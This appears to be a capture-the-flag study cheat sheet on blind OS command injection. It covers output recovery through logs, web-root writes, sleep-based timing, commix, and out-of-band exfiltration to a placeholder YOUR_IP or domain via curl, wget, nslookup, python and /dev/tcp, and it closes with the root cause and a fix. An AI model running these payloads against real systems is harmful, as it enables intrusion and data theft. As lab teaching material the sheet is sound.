# Blind command injection: getting output back

The command runs but its output isn't in the response. Options, best first:

## 1. Is the output written somewhere you can read?
Log pages, "recent activity", report files, generated labels/PDFs, `/static/`. The injected
output lands in that file → read it.
```bash
curl -s -d 'requester=x$(cat /flag/flag)&prio=low' $T/ticket     # response shows nothing
curl -s $T/log | grep -o 'flag{[^}]*}'                          # ...but the log does
```

## 2. Write into the web root yourself
```bash
;cat /flag/flag > /app/static/x.txt        # then GET /static/x.txt
;cp /flag/flag /var/www/html/x.txt
```
Find the web root from errors, `pwd`, or common paths (`/app/static`, `/var/www/html`, `/usr/share/nginx/html`).

## 3. Timing (yes/no per guess)
```bash
;sleep 5                                                      # confirm
;[ "$(cut -c1 /flag/flag)" = "f" ] && sleep 3                # char-by-char
```
`python scripts/injection/blind_cmd_time.py "$T/ping" --data 'host=127.0.0.1;{cmd}' --file /flag/flag`

Standard tool, commix (`t` = time-based, `f` = writes output into the web root and fetches it):
```bash
commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch --technique=t --os-cmd "cat /flag/flag"
commix -u "$T/ping" --data "host=127.0.0.1" -p host --batch --technique=f --web-root /app/static/
```
→ [tools/commix.md](../tools/commix.md)

## 4. Out-of-band (callback to you)
```bash
;curl http://YOUR_IP/$(base64 -w0 /flag/flag)
;wget -qO- "http://YOUR_IP/?d=$(cat /flag/flag|base64 -w0)"
;nslookup $(cat /flag/flag|xxd -p|head -c 60).YOUR_DOMAIN     # DNS exfil
;python3 -c "import urllib.request,base64;urllib.request.urlopen('http://YOUR_IP/?d='+base64.b64encode(open('/flag/flag','rb').read()).decode())"
;bash -c 'cat /flag/flag > /dev/tcp/YOUR_IP/443'              # raw TCP → nc -lvnp 443
```
Listener: `nc -lvnp 443`, `python3 -m http.server 80` (the request line shows the data), or `python scripts/xss/catch_server.py --port 443`
→ [tools/oob-listeners.md](../tools/oob-listeners.md). Lab egress allows only 80/443.

## 5. Reverse shell
→ [11-post-exploitation/reverse-shells.md](../11-post-exploitation/reverse-shells.md)

Seen in: `inj7` (DeskOne: `echo <line> >> /tmp/tickets.log`, read via `/log`).

## Why it happens
Same root cause as [cmdi](cmdi.md) — input reaches a shell — but the command's output isn't
returned (it goes to a log, a file, or nowhere). The injection still runs, so you exfiltrate via
time (`sleep`), a file you can read later, or a network request to yourself.
```python
os.system(f"echo {line} >> /tmp/tickets.log")       # line = "$(cat /flag/flag)" → written to the log
```

## Fix
```python
subprocess.run(f"ping -c 1 {host}", shell=True)                 # vulnerable: a shell parses host
subprocess.run(["ping", "-c", "1", "--", host], shell=False)    # fixed: host is one argument, no shell
```
- Validate the **shape** with an allowlist (`^[a-zA-Z0-9.-]{1,253}$` for a hostname, an IP parser).
- Better: use a library instead of a program (Python `socket`, `tarfile`, `shutil`).
- Run with least privilege (no access to `/flag`, read-only FS).

**Explain it (exam)**: "Blind OS command injection (CWE-78): output isn't shown, but `$(cat /flag/flag)`
inside the logged line is executed by the shell and its result written to the readable log. Fix: no
shell; write files with the language's file API."
